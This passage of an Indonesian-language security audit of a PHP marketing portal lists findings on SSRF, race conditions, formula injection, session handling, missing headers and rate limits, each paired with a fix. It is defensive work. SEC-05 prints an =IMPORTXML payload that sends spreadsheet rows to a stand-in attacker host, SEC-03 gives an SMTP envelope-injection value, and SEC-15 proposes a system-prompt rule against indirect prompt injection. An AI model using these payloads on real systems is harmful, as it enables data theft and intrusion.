#### `SEC-03` — Authenticated SSRF Port-Scanning Internal, Banner Grabbing, Eksfiltrasi Password SMTP Tersimpan & Envelope Injection
- **Severity:** **HIGH** (Estimasi CVSS v3.1: **8.5** — `AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:L/A:L`)
- **Pemetaan Standar:** `OWASP A01:2025 Broken Access Control (SSRF)` & `A04:2025 Cryptographic Failures` | `ASVS V13.2 / V6` | `CWE-918`, `CWE-522`, & `CWE-93`
- **Lokasi Kode:** `marketing/includes/smtp_mailer.php` baris `74–121, 170–174` & `marketing/api.php` baris `2579–2628`
- **Analisis Teknis & Skenario Red Team:**
  Berbeda dengan crawler HTTP di `researcher.php` yang sudah diproteksi SSRF, klien socket SMTP kustom (`tkt_mkt_smtp_send()`) belum memiliki validasi tujuan jaringan:
  1. **Internal Port-Scanning & TCP Banner Grabbing:** Pengguna level `staff` mana pun dapat menyimpan `smtp_host: "127.0.0.1"` (atau IP internal cPanel) dan `smtp_port: 22` / `3306` / `2082` / `6379` (`1..65535`) di `account_security_save`, lalu memanggil `account_smtp_test` (yang belum memiliki rate limit). `stream_socket_client()` membuka socket ke layanan internal server, membedakan port terbuka vs tertutup, dan `smtp_mailer.php:120` menampilkan **hingga `1.024 byte` teks banner layanan internal mentah** ke pesan error JSON!
  2. **Eksfiltrasi Password SMTP Tersimpan (`smtp_pass_enc` Reuse + `encryption: none`):** `api.php:2591` mengizinkan mode tanpa enkripsi (`none`), dan `api.php:2596–2600` tetap mempertahankan `smtp_pass_enc` lama ketika pengguna mengganti `smtp_host` tanpa mengetik ulang password. Jika penyerang membajak sesi browser staf/admin yang terbuka, ia cukup mengganti `smtp_host` ke IP VPS penyerang dengan `smtp_encryption: "none"` dan menekan `Tes Kirim Email` — server langsung mendekripsi App Password korban dan mengirimkannya via `AUTH LOGIN` plaintext ke server penyerang!
  3. **SMTP Envelope Command Injection:** `smtp_mailer.php:170,174` menyisipkan `'MAIL FROM:<' . $fromEmail . '>'` dan `'RCPT TO:<' . $toEmail . '>'` tanpa membuang karakter `<`, `>`, `"`, spasi, `\r`, `\n` (padahal `filter_var(..., FILTER_VALIDATE_EMAIL)` meloloskan *quoted local-part* RFC 5322 seperti `"test> RSET"@example.com`).
- **Rancangan Perbaikan Defensif (P0):**
  1. Validasi `smtp_host` wajib domain publik valid yang seluruh catatan DNS `A`/`AAAA`-nya lolos pemeriksaan IP publik biner (`tkt_mkt_is_public_ip()`), dan kunci koneksi socket langsung ke IP publik hasil resolusi (dengan `peer_name => $host` pada konteks TLS agar verifikasi sertifikat SSL/SNI tetap valid — 0% celah DNS rebinding!).
  2. Batasi `smtp_port` **hanya pada port `465` (`ssl`/Implicit TLS) atau `587` (`tls`/Wajib STARTTLS)** dan **hapus opsi `none` (plaintext TCP)**.
  3. Kosongkan/wajibkan input ulang `smtp_password` setiap kali `smtp_host`, `smtp_port`, atau `smtp_user` diubah.
  4. Tolak alamat email yang mengandung karakter selain himpunan aman (`[a-zA-Z0-9.!#$%&'*+/=?^_`{|}~@-]`), samarkan detail banner TCP mentah pada respons error klien (catat detail hanya di `system_logs`), dan pasang rate-limit `5x / 10 menit` pada `account_smtp_test`.

---

#### `SEC-04` — Torn-Read JSON Database Wipe & Lost-Update Race Condition di Bawah Pemindaian Paralel Red Team
- **Severity:** **HIGH** (Estimasi CVSS v3.1: **8.2** — `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H`)
- **Pemetaan Standar:** `OWASP A10:2025 Mishandling of Exceptional Conditions` | `ASVS V11.1 / V15` | `CWE-362`
- **Lokasi Kode:** `marketing/includes/bootstrap.php` baris `119–164`, `marketing/includes/mailer_notifier.php` baris `245–320`, & `teknotama_api.php` baris `922–993`
- **Analisis Teknis & Skenario Red Team:**
  1. **Risiko Fatal *Torn Read → Full Wipe*:** `tkt_mkt_write_json()` memanggil `file_put_contents($path, $json, LOCK_EX)`. Di PHP/Linux, `file_put_contents` membuka file dengan `O_TRUNC` (**memotong ukuran file menjadi `0 byte` sebelum memperoleh/menyelesaikan penulisan**). Sementara itu, `tkt_mkt_read_json()` membaca file dengan `file_get_contents($path)` **tanpa `flock(LOCK_SH)`**. Ketika scanner Red Team (`Nuclei`/`Burp Intruder`) menembakkan `20–50` request bersamaan (misalnya ke `login.php` yang memperbarui `last_login_at` di `users.json`, atau ke `?action=booking` yang menulis `leads.json`), satu request yang membaca tepat saat file sedang `0 byte` akan mendapatkan `array()` kosong dari `tkt_mkt_read_json()`, lalu menulis kembali `array()` tersebut — **menghapus seluruh daftar akun `users.json` atau seluruh data CRM `leads.json`!**
  2. **Stale Snapshot saat Pengiriman Antrean SMTP (`mailer_notifier.php:247`):** `tkt_mkt_process_outbound_queue()` membaca `leads.json` dan `outbound.json` di awal, menjalankan pengiriman jaringan SMTP selama beberapa detik, lalu menimpa ulang seluruh `leads.json` dari snapshot lama di memori.
- **Rancangan Perbaikan Defensif (P0):**
  1. **Atomic Write via Rename POSIX + Dedicated Lockfile (`data/.locks/<store>.lock`):** Tulis payload JSON ke file sementara (`tempnam`) di direktori yang sama, pastikan `json_encode` valid dan byte tertulis utuh (`fflush`), lalu lakukan `rename($tmp, $path)` di bawah `flock($lockFp, LOCK_EX)`. Di filesystem Linux (`CloudLinux ext4/xfs`), `rename()` bersifat **atomik pada level kernel** — pembaca tidak akan pernah melihat file `0 byte` atau JSON setengah tertulis!
  2. **Transaksi `tkt_mkt_mutate_json($store, $callback)`:** Bungkus seluruh siklus *baca → ubah → tulis* (`tkt_mkt_upsert_item`, `tkt_mkt_delete_item`, perubahan `users.json`, `password_resets.json`, `outbound_quota.json`, pembaruan per-item di `tkt_mkt_process_outbound_queue`, serta sinkronisasi `booking` di `teknotama_api.php`) di bawah satu kunci eksklusif `flock(LOCK_EX)` yang sama sehingga tidak ada *lost update*.

---

#### `SEC-05` — Cross-Boundary Google Sheets Formula Injection (`=IMPORTXML`), Fail-Open Webhook `Code.gs` & Validasi URL GAS
- **Severity:** **HIGH** (Estimasi CVSS v3.1: **7.8** — `AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:L`)
- **Pemetaan Standar:** `OWASP A05:2025 Injection` & `A07:2025 Authentication Failures` | `ASVS V5.3 / V13` | `CWE-1236`, `CWE-306`, & `CWE-918`
- **Lokasi Kode:** `marketing/gas/Code.gs` baris `28–33, 207–230`, `marketing/api.php` baris `1570, 1611–1625`, & `marketing/includes/mailer_notifier.php` baris `469–498`
- **Analisis Teknis & Skenario Red Team:**
  1. **Fail-Open Unauthenticated Webhook (`Code.gs:30`):** Baris `if (expectedSecret && body.shared_secret !== expectedSecret)` berarti jika `SHARED_SECRET` belum/lupa diisi di Script Properties Google Apps Script, gerbang autentikasi menjadi **terbuka penuh** bagi siapa saja yang menemukan URL webhook untuk memodifikasi atau menghapus isi Google Sheet (`full_snapshot`).
  2. **Formula Injection dari Form Publik ke Google Sheets:** Pengunjung anonim di `kontak.html` dapat mengirim nama perusahaan `=IMPORTXML("https://attacker.tld/leak?"&ENCODEURL(JOIN("|",Leads_Pipeline!A2:M2)),"//a")`. Berbeda dengan `export_csv` yang memanggil `tkt_mkt_csv_safe_cell()`, fungsi `tkt_mkt_push_gas_webhook()` dan `Code.gs` (`appendRow` / `setValues`) menulis string tersebut mentah-mentah ke Google Sheets — di mana Google langsung mengevaluasi `=IMPORTXML` di server Google dan membocorkan isi baris spreadsheet ke server penyerang!
  3. **Validasi `gas_webhook_url`:** Berbeda dengan `gdrive_folder_url` dan `gsheet_url` yang sudah dikunci prefix domain Google-nya (`api.php:1550–1560`), `gas_webhook_url` (`api.php:1570`) belum divalidasi harus diawali `https://script.google.com/macros/s/`, padahal `tkt_mkt_push_gas_webhook()` menyalakan `CURLOPT_FOLLOWLOCATION => true`.
- **Rancangan Perbaikan Defensif (P0/P1):**
  1. Ubah `Code.gs` menjadi **Fail-Closed** (`if (!expectedSecret || !timingSafeEqual_(body.shared_secret, expectedSecret))` → tolak `Unauthorized`), dan tambahkan `sanitizeSheetCell_()` (prefix `'` untuk `=`, `+`, `-`, `@`, `\t`, `\r`) baik di `Code.gs` maupun sebelum pengiriman payload di `tkt_mkt_push_gas_webhook()`.
  2. Wajibkan `gas_webhook_url` diawali `https://script.google.com/macros/s/` dengan `CURLOPT_REDIR_PROTOCOLS => CURLPROTO_HTTPS` dan `CURLOPT_MAXREDIRS => 3`.

---

#### `SEC-06` — Sesi Aktif Tidak Dicabut Saat Ganti/Reset Password & Heartbeat `auto_tick` Mematikan Idle Timeout Selamanya
- **Severity:** **HIGH** (Estimasi CVSS v3.1: **7.6** — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N`)
- **Pemetaan Standar:** `OWASP A07:2025 Authentication Failures` | `ASVS V7.2 / V7.3 / V7.4` | `CWE-613`
- **Lokasi Kode:** `marketing/includes/auth.php` baris `46–96, 377–405`, `marketing/api.php` baris `1592–1599, 2557–2567`, & `marketing/assets/app.js` baris `3588–3610`
- **Analisis Teknis & Skenario Red Team:**
  1. **Sesi Lama Tetap Hidup Pasca Reset Password:** Ketika password akun diganti (mandiri via `account_security_save`, direset Admin/CEO via `user_reset_password`, atau dipulihkan via Lupa Password OTP/Key), field `password_updated_at` dicatat di `users.json`, **tetapi `tkt_mkt_current_user()` tidak pernah membandingkan `password_updated_at` terhadap waktu penerbitan sesi (`login_at`)**. Akibatnya, sesi penyerang di perangkat lain tetap aktif meskipun pemilik akun sudah mengganti password! Selain itu, `account_security_save` belum memanggil `session_regenerate_id(true)`.
  2. **Infinite Session akibat `auto_tick`:** Sejak `v7.0.1`, `app.js` memanggil `POST ?action=auto_tick` otomatis setiap 5 menit. Karena `tkt_mkt_start_session()` memperbarui `$_SESSION['_last_activity'] = time()` pada setiap request tanpa terkecuali dan belum memiliki *Absolute Max Session Lifetime*, tab browser yang dibiarkan terbuka tidak akan pernah mengalami idle timeout 8 jam (hidup tanpa batas waktu).
- **Rancangan Perbaikan Defensif (P0):**
  1. Simpan `$_SESSION['_auth_issued_at'] = time()` saat login dan saat pengguna sendiri mengganti passwordnya (diikuti `session_regenerate_id(true)`). Di `tkt_mkt_current_user()`, jika `strtotime($u['password_updated_at']) > $_SESSION['_auth_issued_at']`, langsung hancurkan sesi (`tkt_mkt_logout_user()`) sehingga semua perangkat lain otomatis ter-logout!
  2. Abaikan pembaruan `$_SESSION['_last_activity']` ketika request adalah background heartbeat (`$_GET['action'] === 'auto_tick'`), dan tambahkan **Absolute Session Lifetime 16 jam (`57.600` detik)** sejak `_auth_issued_at`.

---

#### `SEC-07` — Ketiadaan `Content-Security-Policy` (CSP), HSTS, `X-Frame-Options: DENY` & Risiko Supply-Chain CDN Tanpa SRI (`lucide@latest` & `cdn.tailwindcss.com`)
- **Severity:** **HIGH** (Estimasi CVSS v3.1: **7.5** — `AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:N`)
- **Pemetaan Standar:** `OWASP A02:2025 Security Misconfiguration` & `A03:2025 Software Supply Chain Failures` | `ASVS V14.4 / V14.2` | `CWE-829` & `CWE-693`
- **Lokasi Kode:** `marketing/index.php` baris `39, 44`, `marketing/login.php` baris `133, 138`, `marketing/includes/bootstrap.php` baris `40–53`, & `marketing/.htaccess`
- **Analisis Teknis & Skenario Red Team:**
  1. **Rapor Merah pada Semua Automated Security Scanner:** Pemindai standar Red Team (`OWASP ZAP`, `Burp Suite`, `Nuclei`, `Mozilla HTTP Observatory`, `SecurityHeaders.com`) secara otomatis menilai header respons HTTP pada `/marketing/login.php` dan `/marketing/index.php`. Saat ini portal:
     - **Tidak memiliki `Content-Security-Policy` (CSP)** sama sekali (-25 poin pada Mozilla Observatory).
     - **Tidak memiliki `Strict-Transport-Security` (HSTS)**, `Permissions-Policy`, `Cross-Origin-Opener-Policy` (`COOP`), maupun `Cross-Origin-Resource-Policy` (`CORP`).
     - Mengirim `X-Frame-Options: SAMEORIGIN` (`bootstrap.php:44`), bukan `DENY` — artinya jika pernah ada celah di halaman satu origin lain seperti `/games/`, halaman tersebut diizinkan mem-frame `/marketing/` untuk serangan *same-origin clickjacking*.
  2. **Floating Unpinned Third-Party JS (`unpkg.com/lucide@latest` & `cdn.tailwindcss.com`):** Memuat tag `@latest` dari CDN publik tanpa atribut `integrity="sha384-..."` berarti kompromi supply-chain pada paket npm/CDN otomatis mengeksekusi JavaScript pihak ketiga di dalam konteks DOM portal internal yang memegang token CSRF dan seluruh data CRM.
- **Rancangan Perbaikan Defensif (P1):**
  1. **Eliminasi Runtime CDN JS & Self-Host Aset Statis:** Kompilasi class Tailwind yang dipakai `marketing/*.php` & `assets/app.js` menjadi file CSS lokal `marketing/assets/tailwind.min.css` (persis pola produksi `teknotools/assets/css/app.min.css` — nol perubahan tampilan & muat halaman jauh lebih cepat!), simpan `marketing/assets/vendor/lucide.min.js` versi terkunci secara lokal di repo, dan pindahkan konfigurasi GTM/inline script ke file JS lokal sehingga tidak membutuhkan `'unsafe-inline'` atau `'unsafe-eval'` pada `script-src`!
  2. **Pasang Paket Header Golden Standard (`A+` Observatory) di `bootstrap.php` & `marketing/.htaccess`:**
     - `Content-Security-Policy: default-src 'self'; script-src 'self' https://www.googletagmanager.com; style-src 'self' 'unsafe-inline' https://fonts.googleapis.com; font-src 'self' https://fonts.gstatic.com data:; img-src 'self' data: blob: https://www.googletagmanager.com; media-src 'self' blob:; connect-src 'self' https://www.google-analytics.com https://analytics.google.com https://region1.google-analytics.com; frame-src https://drive.google.com https://docs.google.com https://www.youtube-nocookie.com; frame-ancestors 'none'; base-uri 'self'; form-action 'self'; object-src 'none'`
     - `Strict-Transport-Security: max-age=31536000` (saat HTTPS aktif)
     - `X-Frame-Options: DENY`
     - `Permissions-Policy: camera=(), microphone=(), geolocation=(), payment=(), usb=()`
     - `Cross-Origin-Opener-Policy: same-origin` & `Cross-Origin-Resource-Policy: same-origin`

---

#### `SEC-08` — Penyimpanan Plaintext 5 Secret Kredensial Integrasi di `marketing/data/integrations.json`
- **Severity:** **HIGH** (Estimasi CVSS v3.1: **7.2** — `AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N`)
- **Pemetaan Standar:** `OWASP A04:2025 Cryptographic Failures` | `ASVS V6.4 / V14` | `CWE-312`
- **Lokasi Kode:** `marketing/api.php` baris `1563–1581` & `marketing/includes/bootstrap.php` baris `276–287`
- **Analisis Teknis:**
  Lima kredensial rahasia yang diinput Admin IT melalui menu `Pengaturan → Integrasi` (`telegram_bot_token`, `gas_shared_secret`, `tavily_api_key`, `serper_api_key`, dan `cron_secret`) disimpan apa adanya (plaintext) di `marketing/data/integrations.json`. Jika backup folder `data/` diakses pihak tak berwenang atau dibaca oleh proses lain di lingkungan hosting, seluruh token bot dan API key langsung terekspos.
- **Rancangan Perbaikan Defensif (P1):**
  Simpan kelima nilai tersebut dalam bentuk terenkripsi `AES-256-GCM` (`telegram_bot_token_enc`, `gas_shared_secret_enc`, `tavily_api_key_enc`, `serper_api_key_enc`, `cron_secret_enc`) menggunakan kunci aplikasi 256-bit, hapus field plaintext saat `integrations_save`, dan dekripsi otomatis di memori dalam `tkt_mkt_load_config()` (tetap kompatibel mundur membaca dan memigrasikan data lama).

---

### 5.3 Temuan Tingkat `MEDIUM`

#### `SEC-09` — Edge-Case SSRF Bypass pada Dual-Stack IPv6 (`::ffff:7f00:1` / NAT64 `64:ff9b::/96`), `CURL_IPRESOLVE_V4`, & Host Trailing Dot
- **Severity:** **MEDIUM-HIGH** (CVSS ~6.8) | **Standar:** `OWASP A01:2025 (SSRF)` | `ASVS V13.2` | `CWE-918`
- **Lokasi Kode:** `marketing/includes/researcher.php` baris `23–104, 173–175, 1145–1155`
- **Analisis Teknis:**
  1. `tkt_mkt_is_public_ip()` hanya mengekstrak prefix tekstual `::ffff:` bila diikuti format desimal bertitik (`::ffff:127.0.0.1`). Bentuk kanonik heksadesimal IPv4-mapped IPv6 seperti `::ffff:7f00:1` (loopback) atau `::ffff:a9fe:a9fe` (cloud metadata `169.254.169.254`), serta prefix NAT64 `64:ff9b::7f00:1` **tidak ditolak** oleh `filter_var(..., FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE)` di PHP!
  2. `CURLOPT_RESOLVE` hanya mem-pin alamat IPv4 `$resolvedIp`, namun opsi cURL belum memaksa `CURLOPT_IPRESOLVE => CURL_IPRESOLVE_V4` dan belum menormalisasi URL jika host diakhiri titik (`https://target.tld./`), sehingga pada server dual-stack cURL dapat mencoba jalur IPv6 atau gagal mencocokkan entri `CURLOPT_RESOLVE`.
- **Perbaikan Defensif (P0):** Bangun validator IP biner berbasis `inet_pton()` yang memeriksa rentang CIDR biner IPv4 & IPv6 secara eksak (termasuk ekstraksi 4 byte terakhir pada `::ffff:0:0/96` dan `64:ff9b::/96`), rakit ulang URL dengan host ter-normalisasi tanpa titik ujung, dan kunci `CURLOPT_IPRESOLVE => CURL_IPRESOLVE_V4` di seluruh cURL single maupun `curl_multi`.

---

#### `SEC-10` — Streaming Dokumen PDF `inline` Tanpa `Content-Security-Policy: sandbox` & `<iframe>` Eksternal Tanpa Atribut `sandbox`
- **Severity:** **MEDIUM** (CVSS ~6.5) | **Standar:** `OWASP A05:2025` & `A08:2025` | `ASVS V12.4 / V14.4` | `CWE-79` & `CWE-1021`
- **Lokasi Kode:** `marketing/api.php:17–28`, `marketing/includes/projects.php:395–448, 460–520`, & `marketing/assets/app.js` (modal media/workspace preview)
- **Analisis Teknis:**
  1. `doc_view` (`api.php:23–27`) dan `export_csv` (`api.php:17–21`) dieksekusi sebelum `tkt_mkt_send_security_headers(true)` di baris 29. Saat PDF BAST dibuka `inline` di tab browser, respons disajikan dari origin `https://teknotama.com` tanpa header `Content-Security-Policy: default-src 'none'; sandbox`.
  2. `tkt_mkt_parse_embed_link()` (`projects.php:510–518`) mengizinkan URL eksternal bebas (termasuk `http://` atau IP privat LAN) disimpan sebagai lampiran link dan dimuat ke dalam `<iframe>` modal preview tanpa atribut `sandbox`.
- **Perbaikan Defensif (P1):** Tambahkan `Content-Security-Policy: default-src 'none'; img-src 'self' data:; media-src 'self'; style-src 'unsafe-inline'; sandbox` pada `tkt_mkt_stream_attachment()`, batasi mode *iframe embed* hanya untuk host HTTPS allowlist (`drive.google.com`, `docs.google.com`, `www.youtube-nocookie.com`) dengan atribut `sandbox="allow-scripts allow-same-origin"` + `referrerpolicy="no-referrer"`, dan blokir URL non-HTTPS / IP privat di `tkt_mkt_parse_embed_link()` (tautan HTTPS pihak ketiga lainnya dibuka aman sebagai tombol *Buka Tautan Eksternal* `rel="noopener noreferrer"`).

---

#### `SEC-11` — Celah Rate-Limiter, Bypass Kuota Harian Email via `lead_send_email`, Bug Lockout NAT Kantor & Batas Ukuran Body
- **Severity:** **MEDIUM** (CVSS ~6.4) | **Standar:** `OWASP A07:2025` & `A06:2025` | `ASVS V6.2 / V11` | `CWE-307` & `CWE-770`
- **Lokasi Kode:** `marketing/includes/bootstrap.php:290–316, 377–385`, `marketing/includes/auth.php:314`, `marketing/api.php:1161–1212`, `marketing/cron.php:18–35`
- **Analisis Teknis:**
  1. `POST ?action=lead_send_email` (`api.php:1161`) mengirim email langsung tanpa memeriksa/mengonsumsi `outbound_daily_limit` (`tkt_mkt_get_outbound_quota`) dan tanpa rate-limit per menit, sehingga kuota anti-spam `25 email/hari` dapat dilewati sepenuhnya.
  2. Endpoint `login.php` mode `setup`, `cron.php?key=...`, `account_security_save` (percobaan tebak `current_password`), `account_smtp_test`, `sync_gas`, dan `export_csv` belum memiliki rate-limit.
  3. Di `auth.php:314`, `tkt_mkt_check_rate_limit('login_fail_' . $ip, 10, 600)` menambah hitungan **sebelum** mengecek password, sehingga 10 login yang **berhasil** dari Wi-Fi kantor yang sama dalam 10 menit ikut mengunci kantor tersebut (`HTTP 429`).
  4. `tkt_mkt_read_json_body()` membaca `php://input` tanpa batas ukuran (potensi memory DoS), `data/ratelimit/*.json` belum memiliki *garbage collection*, dan sinkronisasi publik `booking` ke `leads.json` belum membatasi jumlah lead publik per jam.
- **Perbaikan Defensif (P1):** Gunakan rate-limiter ber-`flock` dengan pemisahan `check` vs `hit` pada login (hanya catat kegagalan + tambahkan throttle per-username), tambahkan *probabilistic GC* pada `data/ratelimit/`, batasi `php://input` maksimal `512 KB`, wajibkan `lead_send_email` memeriksa & mengonsumsi kuota harian + rate-limit, serta tambahkan throttle pada `setup`, `cron.php`, `account_security_save`, `account_smtp_test`, `sync_gas`, dan `export_csv`.

---

#### `SEC-12` — Enumerasi Akun via Selisih Waktu (*Timing Oracle*) & Bocoran Versi PHP di Endpoint Publik `?action=health`
- **Severity:** **MEDIUM** (CVSS ~5.9) | **Standar:** `OWASP A07:2025` & `A02:2025` | `ASVS V6.2 / V14.3` | `CWE-200`, `CWE-204`, `CWE-208`
- **Lokasi Kode:** `marketing/includes/auth.php:350–365, 513–585`, `marketing/login.php:311`, `marketing/api.php:31–40`, & `teknotama_api.php:48–62`
- **Analisis Teknis:**
  1. Saat username tidak terdaftar di `tkt_mkt_attempt_login()`, loop selesai dalam `< 1 ms` tanpa menjalankan `password_verify()` (~70 ms), dan form Lupa Password OTP mengembalikan pesan eksplisit *"Akun atau email pemulihan tersebut tidak terdaftar"* beserta alamat `alert_email_to` di HTML publik `login.php`.
  2. `GET /marketing/api.php?action=health` dan `GET /teknotama_api.php?action=health` dapat diakses tanpa autentikasi dan menampilkan versi eksak **`"php_version": "8.3.37"`** / **`"7.2.34"`** (mengungkapkan revert `ea-php72` ke penguji!), `setup_status`, `data_dir_writable`, dan `booking_target`.
- **Perbaikan Defensif (P1):** Eksekusi `password_verify($password, $dummyBcryptHash)` saat username tidak ditemukan agar waktu respons seragam; tampilkan pesan seragam pada permintaan OTP (*"Jika akun dan email pemulihan terdaftar, kode OTP telah dikirim — periksa kotak masuk Anda"*); hapus tampilan `alert_email_to` di halaman publik `login.php`; dan batasi respons publik `?action=health` hanya ke `{"ok":true,"status":"healthy"}` (tampilkan diagnostik detail hanya jika sesi `Admin IT` terautentikasi).

---

#### `SEC-13` — Sanitasi CRLF Subject & Nama Tampilan `Reply-To` pada `teknotama_api.php?action=booking` (Kompatibilitas Root PHP 7.2)
- **Severity:** **MEDIUM** (CVSS ~5.8) | **Standar:** `OWASP A05:2025 Injection` | `ASVS V5` | `CWE-93`
- **Lokasi Kode:** Root `teknotama_api.php` baris `773, 813, 831`
- **Analisis Teknis:** Karena root `/public_html/.htaccess` sesekali di-revert cPanel ke `ea-php72` (`PHP 7.2.34`), parameter `$subject` pada `mail()` di PHP 7.2 belum sepenuhnya kebal terhadap karakter baris baru. Pada baris 773, `$service` hanya dipotong panjangnya tanpa menghapus `\r`/`\n` sebelum digabung ke `$subject` (`baris 813`), dan `$safeCompany` pada header `Reply-To` (`baris 831`) belum membuang delimiter RFC 5322 (`<>",;:\\`).
- **Perbaikan Defensif (P0):** Bersihkan seluruh karakter kontrol `[\x00-\x1F\x7F]` dari `$service`, `$subject`, `$safeName`, dan `$safeCompany`, serta format display-name `Reply-To` dengan aman.

---

#### `SEC-14` — Penguatan Batas Hak Akses RBAC pada Pengaturan Bersama (`sync_gas`, `rss_feed_*`, `funnel_traffic_save`)
- **Severity:** **MEDIUM** (CVSS ~5.4) | **Standar:** `OWASP A01:2025 Broken Access Control` | `ASVS V8` | `CWE-285`
- **Lokasi Kode:** `marketing/api.php` baris `1611–1625, 2295–2398`
- **Analisis Teknis:** Ketika Red Team menguji eskalasi hak akses vertikal (`WSTG-ATHZ-01`) menggunakan akun `Marketing` (`staff`), akun tersebut saat ini dapat memodifikasi/menghapus daftar sumber RSS global (`rss_feed_save`, `rss_feed_delete`, `rss_feed_toggle`, `rss_load_presets`), menimpa angka trafik TOFU perusahaan (`funnel_traffic_save`), dan memicu pengiriman snapshot penuh seluruh database ke Google Sheets (`sync_gas`).
- **Perbaikan Defensif (P1):** Kunci mutasi konfigurasi sumber RSS global, input metrik trafik TOFU, dan trigger `sync_gas` penuh ke minimal `Ketua Marketing` (`tkt_mkt_require_supervisor_role($user)`: `manager`, `ceo`, `admin`), sementara staf `Marketing` tetap dapat memindai berita (`rss_scan_now`), meriset prospek, mengelola Pipeline/Site, mengunggah BAST, memakai kalkulator estimasi, dan mengirim email prospek tanpa hambatan.

---

#### `SEC-15` — Delimiter Anti-Indirect Prompt Injection & Perluasan PII Masking (NIK/NPWP 16 Digit & PSTN Kode Area)
- **Severity:** **MEDIUM** (CVSS ~5.3) | **Standar:** `OWASP A06:2025` & `OWASP LLM01:2025` | `ASVS V5` | `CWE-77` & `CWE-359`
- **Lokasi Kode:** `marketing/includes/ai_proxy.php:66–87, 250–340` & `marketing/includes/researcher.php:1250–1340`
- **Analisis Teknis:** Teks hasil scrape website eksternal/RSS perlu dibungkus pembatas `<untrusted_external_content>` dengan instruksi sistem eksplisit agar LLM menolak instruksi tersembunyi di dalam HTML target (*indirect prompt injection*). Selain itu, `tkt_mkt_mask_pii_text()` perlu diperluas agar menyamarkan format **NPWP 15/16 digit (`XX.XXX.XXX.X-XXX.XXX`)**, **NIK 16 digit**, dan nomor telepon kantor `(021) xxx-xxxx` di dalam teks bebas sebelum dikirim ke provider LLM free-tier.
- **Perbaikan Defensif (P1):** Tambahkan sanitasi tag pembatas + aturan anti-prompt-injection di seluruh *system prompt* `ai_proxy.php` & `researcher.php`, serta perluas pola regex `tkt_mkt_mask_pii_text()`.

---

### 5.4 Temuan Tingkat `LOW` (*Defense-in-Depth & Blue-Team Visibility*)

| ID | Temuan & Lokasi | Standar | Perbaikan Defensif (P2) |
| :--- | :--- | :--- | :--- |
| **`SEC-16`** | **Mandiri HTTPS Redirect & Blokir Dotfiles/Backup di `marketing/.htaccess`** (`marketing/.htaccess:1–34`) — Jika root `.htaccess` terganggu cron cPanel, `/marketing/` perlu memaksa HTTPS sendiri dan memblokir `^\.`, `*.bak`, `*.old`, `*.orig`, `*.swp`, `*~`, `*.lock`, `*.sql`, `*.sqlite*`, `*.example.php`. | `OWASP A02:2025` (`CWE-538`) | Tambahkan aturan redirect HTTP → HTTPS mandiri (kecuali localhost dev) dan perluas `<FilesMatch>` di `marketing/.htaccess`. |
| **`SEC-17`** | **Batas Atas Panjang Password & Penolakan Password Lemah Umum** (`api.php:2444, 2479, 2558`, `auth.php:487, 610`) — `user_save` belum membatasi `<= 128` karakter dan belum menolak password trivial (`12345678`, `password`, sama dengan `username`). | `OWASP A07:2025` (`CWE-521`) | Seragamkan validasi password di satu helper `tkt_mkt_validate_password_strength($password, $username)` (8–128 char, tolak daftar password umum & kesamaan dengan username). |
| **`SEC-18`** | **Forensik IP & Alert Deteksi Serangan di `system_logs.json`** (`includes/bootstrap.php:225–255`) — Log belum menyimpan alamat `ip` peminta dan belum menandai event `SECURITY` (login/OTP gagal beruntun, percobaan SSRF, akses ditolak `403`). | `OWASP A09:2025` (`ASVS V16`) | Tambahkan field `ip` pada setiap entri `tkt_mkt_log()` (naikkan kapasitas simpan ke `500` entri) dan kirim alert Telegram `SECURITY` ber-throttle saat terjadi percobaan brute-force/SSRF. |
| **`SEC-19`** | **Garbage Collection File Sesi Kustom (`data/sessions/`)** (`includes/auth.php:18–45`) — Pada beberapa distro CloudLinux, `session.gc_probability=0` membuat file sesi lama di folder kustom tidak otomatis terhapus dari disk. | `OWASP A02:2025` (`CWE-16`) | Setel `ini_set('session.gc_probability', '1')` & `ini_set('session.gc_divisor', '50')` serta hapus file sesi fisik saat `logout`. |
| **`SEC-20`** | **Hardening Non-Eksekusi pada `data/uploads/.htaccess`** (`includes/projects.php:15–35`) — Perkuat `Require all denied` dengan `Options -Indexes -ExecCGI` untuk jaminan berlapis non-eksekusi skrip. | `OWASP A08:2025` (`ASVS V12`) | Perbarui template `.htaccess` otomatis pada `data/`, `data/uploads/`, `data/sessions/`, dan `data/ratelimit/`. |

---

## 6. Roadmap & Realisasi Hardening (`v8.1 Security Hardening`) — SELESAI (14 Des 2026)

Seluruh **3 gelombang terintegrasi (`P0 + P1 + P2`)** telah dieksekusi lengkap pada rilis `v8.1` (`2026-12-14`) dan lulus seluruh pengujian statis, regresi keamanan (`87` asersi), unit backend (`8` suite), dan *headless Chrome E2E* (`4` suite):

### Gelombang P0 — Penutupan Celah Kritis, SSRF, & Ketahanan Scanner (~40 Menit) — **WAJIB SEBELUM TES**
1. **Auth & OTP Isolation (`SEC-01`, `SEC-06`, `SEC-17`):**
   - Hapus total kode OTP dari pesan Telegram; wajibkan email pribadi terdaftar untuk OTP (tanpa fallback `alert_email_to`).
   - Invalidasi seluruh sesi lama saat password berubah (`password_updated_at > _auth_issued_at`), rotasi ID sesi saat ganti password, pisahkan `auto_tick` dari `_last_activity`, dan tambahkan *Absolute Session Timeout* 16 jam.
2. **Pemisahan Kunci Master & Hardening Root `teknotama_api.php` (`SEC-02`, `SEC-13`):**
   - Kunci `teknotama_get_client_ip()` ke `$_SERVER['REMOTE_ADDR']` saja (tutup bypass `CF-Connecting-IP`), tambahkan rate-limit ber-`flock` pada `testimonials_delete` & `testimonials_save`, serta sanitasi CRLF `$service`/`Reply-To` di `booking` (100% kompatibel `PHP 7.2.34`–`8.3.37`!).
   - Bangkitkan kunci enkripsi khusus 256-bit `marketing/data/.app_key` (dengan migrasi pembacaan otomatis dari kunci lama sehingga data SMTP yang sudah tersimpan tidak rusak!) dan pisahkan/perketat pemakaian `cms_admin_key` dengan rate-limit ketat per-IP & per-target.
3. **Atomic Storage & Transaksi Anti-Wipe (`SEC-04`):**
   - Implementasikan `tempnam` + `rename` atomik + `tkt_mkt_mutate_json()` ber-`flock(LOCK_EX)` di `bootstrap.php`, `mailer_notifier.php`, dan bridge `teknotama_api.php`.
